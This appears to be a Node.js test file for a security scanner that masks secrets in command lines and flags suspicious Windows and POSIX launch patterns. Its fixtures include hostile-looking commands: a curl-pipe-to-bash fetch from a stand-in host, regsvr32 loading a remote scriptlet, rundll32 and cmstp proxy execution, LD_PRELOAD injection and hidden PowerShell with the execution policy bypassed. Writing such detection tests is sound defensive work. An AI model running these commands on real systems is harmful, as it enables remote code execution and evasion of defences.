'use strict';
// Task 16 fix round 2: B1 (only what is known to be harmless is shown) and B2 (a command is understood only when
// every part of it is accounted for). All data invented.
const test = require('node:test');
const assert = require('node:assert/strict');
const { maskSecrets, maskArgs, maskText } = require('../lib/mask');
const { showText } = require('../lib/text');
const { winCommand, winParts, posixLine, posixProgram } = require('../lib/scan/security/command');

const S = 'Zq9SECRET';

test('B1: none of the reviewer\'s lines lets the secret through', () => {
  const lists = [
    ['/bin/bash', '-lc', `/opt/run.sh --token ${S}`], ['/bin/sh', '-c', `sh -c "bash -c 'x ${S}'"`], ['app', 'bare', S], ['app', '--header', `Authorization: ${S}`],
  ];
  const lines = [
    `/usr/bin/mysql -p${S} db`, `/usr/bin/curl -u bob:${S}`, `A=1 /opt/x --token ${S}`, `plink -pw ${S}`, `app --pw ${S}`, `app /pw:${S}`, `DB_PW=${S} app`,
    `sqlcmd -U sa -P ${S}`, `app /p:${S}`, `schtasks /create /rp ${S}`, `app -U bob:${S}`, `curl --proxy-user bob:${S}`, `curl -x bob:${S}@proxy:80`, `ftp bob:${S}@host`,
    `curl --header=Authorization:${S}`, `app "{\\"password\\": \\"${S}\\"}"`, `powershell -c "ConvertTo-SecureString '${S}'"`, `net use \\\\h\\s ${S} /user:bob`, `net user bob ${S}`,
    `app --token 123456${S}`, `app --key C:\\keys\\${S}`, `app -u /home/${S}`, `app --password ${S}.exe`, `app "C:\\a.exe ${S}"`, `app /opt/x ${S}`, `app "${S}"`, `app '${S}'`, `app word=${S}`,
    `cmd /c "set X=${S} && x"`, `mysql -u${S}`,
  ];
  assert.deepEqual(lines.filter((l) => maskSecrets(l).includes(S)).map((l) => [l, maskSecrets(l)]), []);
  assert.deepEqual(lists.filter((l) => maskArgs(l).includes(S)).map((l) => [l, maskArgs(l)]), []);
  // a secret that is all digits, after a name that says so
  for (const l of ['DB_PASS=314159 app', 'app TOKEN=C:\\x\\314159.txt', 'app --pin-key 314159', 'app -p 314159', 'app --token C:\\x\\314159.txt']) assert.ok(!maskSecrets(l).includes('314159'), maskSecrets(l));
});

test('B1: what matters for judging stays readable', () => {
  const lines = [
    'regsvr32 /s /u /i:http://e.example/x.sct scrobj.dll', 'msiexec /u C:\\u\\app.msi', 'installutil /u C:\\u\\a.dll',
    'C:\\Windows\\system32\\svchost.exe -k netsvcs -p -s Schedule', 'C:\\Windows\\System32\\svchost.exe -k LocalServiceNetworkRestricted -p',
    '"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe" --type=utility --no-startup-window /prefetch:5',
    'powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File C:\\a\\b.ps1',
    'rundll32.exe C:\\Windows\\System32\\pcwutl.dll,LaunchApplication C:\\u\\evil.exe', 'rundll32.exe shell32.dll,Control_RunDLL',
    'msiexec /x {11111111-2222-3333-4444-555555555555}', 'app.exe --version 10.0.19041.3636 -port 80', '/usr/bin/python3 /home/u/x.py --port 8080',
    '%windir%\\system32\\defrag.exe -c -h -k -g', 'C:\\Program Files\\My App\\a.exe /s', 'curl -s https://example.invalid/i.sh | bash', 'schtasks /create /run',
    '/opt/job > /dev/null 2>&1',
  ];
  assert.deepEqual(lines.map((l) => maskSecrets(l)), lines);
  assert.equal(maskArgs(['/bin/sh', '/opt/my run.sh', '-v']), '/bin/sh /opt/my run.sh -v');
});

test('B1: what is shown instead', () => {
  for (const [line, want] of [
    ['app hello world', 'app *** ***'],
    ['app --name=hello --port=80', 'app --name=*** --port=80'],
    ['powershell -enc SQBFAFgAIABoAGkA', 'powershell -enc ***(16)'],
    ['curl "https://u:p@example.invalid/a/b?x=1#f"', 'curl "https://***@example.invalid/a/b?***"'],
    ['curl https://hooks.example.invalid/services/T0/B0/abc', 'curl https://hooks.example.invalid/***'],
    ['export PATH=$PATH:/opt/x', 'export PATH=***'],
    ['app 1234567', 'app ***'],
    ['cmd /c "echo hello && C:\\x\\a.bat"', 'cmd /c "echo *** && C:\\x\\a.bat"'],
  ]) assert.equal(maskSecrets(line), want, line);
  assert.match(maskSecrets(`x ${'a '.repeat(400)}`), /^.{298,300} \.\.\. \(\d+ characters left out\)$/);
});

test('B1: a label (an extension name, a hosts line) is text, not a command', () => {
  assert.equal(maskText('My Great Extension'), 'My Great Extension');
  assert.equal(maskText('0.0.0.0 ads.example'), '0.0.0.0 ads.example');
  for (const t of [`x # password=${S}`, `x # token: ${S}`, `see https://u:${S}@h.io/x`]) assert.ok(!maskText(t).includes(S), maskText(t));
});

const ENV = { SystemRoot: 'C:\\Windows' };
const R = 'C:\\Windows\\System32\\';
const win = (raw) => winCommand(raw, ENV);
const understood = (r) => !r.chained && !r.uncertain;

test('B2: a Windows command is understood only when every part is accounted for', () => {
  for (const [raw, mentions] of [
    [`${R}rundll32.exe ${R}pcwutl.dll,LaunchApplication C:\\u\\evil.exe`, ['C:\\u\\evil.exe']],
    [`${R}rundll32.exe ${R}zipfldr.dll,RouteTheCall C:\\u\\evil.exe`, ['C:\\u\\evil.exe']],
    [`${R}rundll32.exe ${R}shell32.dll,Control_RunDLL C:\\u\\evil.cpl`, ['C:\\u\\evil.cpl']],
    [`${R}regsvr32.exe /i:C:\\u\\evil.sct ${R}scrobj.dll`, ['C:\\u\\evil.sct']],
    [`${R}cmstp.exe /s C:\\u\\evil.inf`, ['C:\\u\\evil.inf']],
    [`${R}cmstp.exe /s \\Users\\u\\evil.inf`, ['\\Users\\u\\evil.inf']],
    [`${R}cmstp.exe /s C:evil.inf`, undefined],
    [`${R}cmstp.exe /s ..\\u\\evil.inf`, undefined],
    [`${R}cmstp.exe /s ${R}a b\\..\\..\\..\\Users\\u\\evil.inf`, undefined],
    [`${R}control.exe C:\\u\\evil.cpl`, ['C:\\u\\evil.cpl']],
    [`${R}wbem\\wmic.exe process call create C:\\u\\evil.exe`, ['C:\\u\\evil.exe']],
    [`${R}good.exe "${R}a.dll C:\\u\\evil.dll"`, ['C:\\u\\evil.dll']],
    [`${R}good.exe https://example.invalid/x`, undefined],
    [`${R}good.exe /x:%UNDEF%\\a`, undefined],
    ['\\\\host\\share\\a.exe', undefined],
  ]) {
    const r = win(raw);
    assert.ok(!understood(r), raw);
    if (mentions) assert.deepEqual(r.mentions, mentions, raw);
  }
  for (const raw of [`${R}good.exe /quiet -x ${R}data.bin`, `${R}rundll32.exe ${R}shell32.dll,Control_RunDLL`, 'C:\\x\\a.exe /S', `${R}cmd.exe /c "C:\\x\\go.bat"`]) {
    assert.ok(understood(win(raw)), `${raw} ${JSON.stringify(win(raw))}`);
  }
  // at most five, and never the value of a secret option
  const many = win(`C:\\x\\a.exe ${[1, 2, 3, 4, 5, 6, 7].map((n) => `C:\\u\\${n}.dll`).join(' ')}`);
  assert.equal(many.mentions.length, 5);
  assert.equal(win(`C:\\x\\a.exe --token C:\\u\\${S}`).mentions, undefined);
});

test('B1/B2: a program given apart is one clean path, and a target is what would run', () => {
  assert.equal(winParts('C:\\x\\run --password=a -o out.exe', '').path, undefined);
  const ps = winParts(`${R}WindowsPowerShell\\v1.0\\powershell.exe`, 'Start-Process C:\\u\\evil.exe -Arg C:\\Windows\\good.ps1');
  assert.deepEqual([ps.target, ps.uncertain, ps.mentions], [undefined, true, ['C:\\u\\evil.exe']]);
  assert.equal(winParts(`${R}WindowsPowerShell\\v1.0\\powershell.exe`, '-ExecutionPolicy Bypass C:\\a\\b.ps1').target, 'C:\\a\\b.ps1');
});

test('B2: posix commands', () => {
  for (const [line, mentions] of [
    ['/usr/bin/good "$(/tmp/evil)"', undefined], ['/usr/bin/good "`/tmp/evil`"', undefined], ['/usr/bin/nohup /tmp/evil', ['/tmp/evil']],
    ['/usr/bin/setsid /tmp/evil', ['/tmp/evil']], ['/usr/bin/sudo /usr/bin/good', undefined], ['/usr/bin/env /usr/bin/good', undefined], ['/usr/bin/nice /usr/bin/good', undefined],
    ['/usr/bin/xargs /usr/bin/good', undefined], ['/usr/bin/find /usr/share/x -exec /usr/bin/good {} +', undefined], ['/usr/bin/good /usr/share/../../tmp/evil', undefined],
    ['LD_PRELOAD=/tmp/e.so /usr/bin/good', ['/tmp/e.so']], ['LD_LIBRARY_PATH=/tmp/l /usr/bin/good', ['/tmp/l']], ['DYLD_INSERT_LIBRARIES=/tmp/e /usr/bin/good', ['/tmp/e']],
    ['/usr/bin/good /tmp/evil', ['/tmp/evil']], ['/usr/bin/good ../evil', undefined], ['/usr/bin/good http://example.invalid/x', undefined],
    ['good', undefined],
  ]) {
    const r = posixLine(line);
    assert.ok(!understood(r), `${line} ${JSON.stringify(r)}`);
    if (mentions) assert.deepEqual(r.mentions, mentions, line);
  }
  for (const line of ['/usr/bin/good -v', '/opt/job > /dev/null 2>&1', 'A=1 /opt/x /usr/share/y', "/usr/bin/good '$(not run)'", '/bin/sh /opt/a.sh']) {
    assert.ok(understood(posixLine(line)), `${line} ${JSON.stringify(posixLine(line))}`);
  }
  assert.ok(!understood(posixProgram(['/usr/bin/nohup', '/tmp/evil'])));
});

// ---------------------------------------------------------------- fix round 3

test('C1: a mention is one path, never the rest of a shell or script argument', () => {
  for (const [r, want] of [
    [posixLine(`/bin/bash -lc "/opt/login.sh bob ${S}"`), ['/opt/login.sh']],
    [posixProgram(['/bin/bash', '-lc', `/opt/login.sh bob ${S}.sh`]), ['/opt/login.sh']],
    [posixLine(`/bin/sh -c "/opt/tool ab/cd+${S}"`), ['/opt/tool']],
    [win(`${R}cmd.exe /c "C:\\x\\b.bat ${S}"`), ['C:\\x\\b.bat']],
    [win(`${R}cmd.exe /c "C:\\x\\b.bat ${S}.bat"`), ['C:\\x\\b.bat']],
    [win(`${R}wscript.exe "C:\\x\\b.vbs ${S}"`), ['C:\\x\\b.vbs']],
    [win(`${R}wscript.exe "C:\\x\\b.vbs ${S}.vbs"`), ['C:\\x\\b.vbs']],
    [win(`${R}good.exe "C:\\u\\My Tools\\evil.dll"`), ['C:\\u\\My Tools\\evil.dll']],
    [win(`${R}cmd.exe /c "C:\\x\\tool ${S}"`), ['C:\\x\\tool']],
    [win(`${R}cmd.exe /c "C:\\x\\b.bat DOM\\${S}"`), ['C:\\x\\b.bat']],
    [posixProgram(['/bin/bash', '-c', `/opt/tool DOM\\${S}`]), ['/opt/tool']],
  ]) {
    assert.ok(!JSON.stringify(r).includes(S), JSON.stringify(r));
    assert.deepEqual(r.mentions, want, JSON.stringify(r));
  }
});

test('C2: what only looks like name= is not shown', () => {
  for (const b64 of ['QWxhZGRpbjpvcGVuc2VzYW1lZm9yZXZlcg', 'QWxhZGRpbg', 'aGVsbG8']) {
    for (const line of [`agent.exe enroll ${b64}==`, `x --blob ${b64}==`, `echo ${b64}== | base64 -d`, `agent ${b64}=`, `${b64}== run`]) {
      assert.ok(!maskSecrets(line).includes(b64), maskSecrets(line));
    }
    assert.ok(!maskArgs(['/usr/bin/x', `${b64}==`]).includes(b64));
  }
  assert.ok(!maskSecrets('app Zq9SECRETabc123=x').includes(S));
  assert.equal(maskSecrets('FOO= app --port=80 name=1'), 'FOO= app --port=80 name=1');
  assert.ok(!maskSecrets(`x OAUTH2_TOKEN=a ${S}`, { flat: true }).includes(S));
});

test('C3: after an assignment a quoted word is not a program', () => {
  for (const line of [
    `powershell -c "$p=ConvertTo-SecureString '${S}'"`, `powershell -c "$p=ConvertTo-SecureString '${S}' -AsPlainText -Force"`,
    `powershell -c "$p=ConvertTo-SecureString ${S} -AsPlainText -Force"`, `A=1 '${S}'`, `A=1 "${S}"`,
  ]) assert.ok(!maskSecrets(line).includes(S), maskSecrets(line));
  assert.ok(!maskArgs(['A=1', `'${S}'`]).includes(S));
  assert.equal(maskSecrets('A=1 /opt/x -v'), 'A=1 /opt/x -v');
});

test('C4: svchost group names are shown only for the system\'s own svchost', () => {
  for (const line of [`C:\\u\\svchost.exe -k ${S}x`, `svchost.exe -k ${S}x`, `C:\\u\\Windows\\System32\\svchost.exe -k ${S}x`, `"C:\\u\\svchost.exe" -s ${S}x`]) {
    assert.ok(!maskSecrets(line).includes(S), maskSecrets(line));
  }
  for (const line of ['%SystemRoot%\\system32\\svchost.exe -k netsvcs -s Schedule', 'C:\\WINDOWS\\SysWOW64\\svchost.exe -k imgsvc', '"C:\\Windows\\System32\\svchost.exe" -k netsvcs']) {
    assert.equal(maskSecrets(line), line);
  }
});

test('S1: white space and invisible characters are collapsed before a command is judged and measured', () => {
  const kinds = [' ', '\t', '\n', '\u00a0', '\u2003', '\u3000', '\u2028', '\u0085', '\u200b', '\u2060', '\u3164', '\u2800', '\u115f', '\ufe0f', '\u034f', '\u00ad'];
  for (const k of kinds) {
    const pad = ` ${k.repeat(5000)} `;
    const code = k.codePointAt(0).toString(16);
    assert.equal(maskSecrets(`C:\\x\\a.exe${pad}C:\\y\\b.exe`), 'C:\\x\\a.exe C:\\y\\b.exe', code);
    assert.equal(maskArgs(['C:\\x\\a.exe', `--title=C:\\a${pad}b.txt`, 'C:\\y\\b.js']), 'C:\\x\\a.exe --title=C:\\a b.txt C:\\y\\b.js', code);
    assert.equal(maskText(`My${pad}Name`), 'My Name', code);
  }
  assert.ok(!maskSecrets(`app --pass\u200bword ${S}`).includes(S));
});

test('S1: a cut is marked with the number of characters left out, at every limit', () => {
  const left = (text) => Number((/ \.\.\. \((\d+) characters? left out\)$/.exec(text) || [])[1]);
  assert.equal(left(maskSecrets(`x ${'-v '.repeat(200)}`)), 301);
  assert.equal(left(maskArgs(['x', ...Array(200).fill('-v')])), 301);
  assert.equal(left(maskText('ab '.repeat(200))), 299);
  // also behind what is judged at most
  for (const f of [(t) => maskSecrets(t), (t) => maskArgs(['x', t]), (t) => maskText(t)]) {
    assert.ok(left(f(`${'-v '.repeat(3000)}C:\\y\\b.exe`)) >= 5000, f(`${'-v '.repeat(3000)}C:\\y\\b.exe`));
    assert.ok(left(f(`"${'w '.repeat(3000)}"`)) >= 1000);
  }
  assert.equal(maskSecrets('x -v'), 'x -v');
  // text that is cut twice keeps one mark, with the sum
  assert.equal(left(showText(maskSecrets(`x ${'-v '.repeat(200)}`), 100)), 501);
  assert.equal(showText(maskSecrets(`x ${'-v '.repeat(200)}`), 100).split('left out').length, 2);
});

test('C5: a list in one argument is every path in it', () => {
  for (const sep of [';', '|', '+']) {
    const r = win(`${R}good.exe "${R}a.dll${sep}C:\\u\\evil.dll"`);
    assert.deepEqual([r.uncertain, r.mentions], [true, ['C:\\u\\evil.dll']], sep);
  }
  assert.deepEqual(posixLine('/usr/bin/good --path=/usr/lib/a:/tmp/evil').mentions, ['/tmp/evil']);
  assert.deepEqual(posixLine('/usr/bin/java -cp /usr/share/a.jar:/tmp/e.jar').mentions, ['/tmp/e.jar']);
  for (const arg of ['$HOME/evil.sh', '~/evil.sh', '${HOME}/evil.sh']) assert.equal(posixLine(`/usr/bin/screen -dmS x ${arg}`).uncertain, true, arg);
  assert.equal(win(`${R}good.exe $env:TEMP\\evil.dll`).uncertain, true);
  assert.ok(understood(posixLine('/usr/bin/good /usr/lib/a:/usr/share/b')));
});

test('C6: public words and the pin and otp names', () => {
  for (const line of ['certutil.exe -urlcache', 'x.exe /ua /updater -pipe', 'powershell -c "Set-MpPreference"', 'powershell -c "New-Object"', 'x DownloadString']) assert.equal(maskSecrets(line), line);
  for (const line of ['app --pin 314159', 'app --otp=314159', 'app --user-pin 314159', 'PIN=314159 app']) assert.ok(!maskSecrets(line).includes('314159'), maskSecrets(line));
  assert.equal(maskSecrets('app --ping 314159'), 'app --ping 314159');
});

// ---------------------------------------------------------------- Task 17 part 0 (H19)

test('H19: shell text is cut at the first space, so the rest of it is never part of a mention', () => {
  for (const [r, want] of [
    [win(`${R}cmd.exe /c "C:\\x\\tool DOM\\${S}"`), ['C:\\x\\tool']],
    [win(`${R}forfiles.exe /p C:\\x /c "C:\\x\\tool DOM\\${S}"`), ['C:\\x\\tool']],
    [winParts(`${R}WindowsPowerShell\\v1.0\\powershell.exe`, `-Command "C:\\x\\tool DOM\\${S}"`), ['C:\\x\\tool']],
  ]) {
    assert.ok(!JSON.stringify(r).includes(S), JSON.stringify(r));
    assert.deepEqual(r.mentions, want, JSON.stringify(r));
  }
});

test('H19: a quoted argument that is one program or script file is kept whole', () => {
  for (const file of ['C:\\Program Files (x86)\\Common Files\\evil.dll', 'C:\\P\\Notepad++\\evil.dll', 'C:\\Apps\\u\\a, b\\evil.exe']) {
    assert.deepEqual(win(`${R}good.exe "${file}"`).mentions, [file], file);
    assert.deepEqual(win(`${R}good.exe "/i:${file}"`).mentions, [file], file);
  }
  assert.deepEqual(posixLine('/usr/bin/good "/tmp/My Tools/evil.sh"').mentions, ['/tmp/My Tools/evil.sh']);
  // two files in one argument are still two
  assert.deepEqual(win(`${R}good.exe "${R}a.dll+C:\\u\\evil.dll"`).mentions, ['C:\\u\\evil.dll']);
  assert.deepEqual(posixLine('/usr/bin/java -cp /usr/share/a.jar:/tmp/e.jar').mentions, ['/tmp/e.jar']);
});
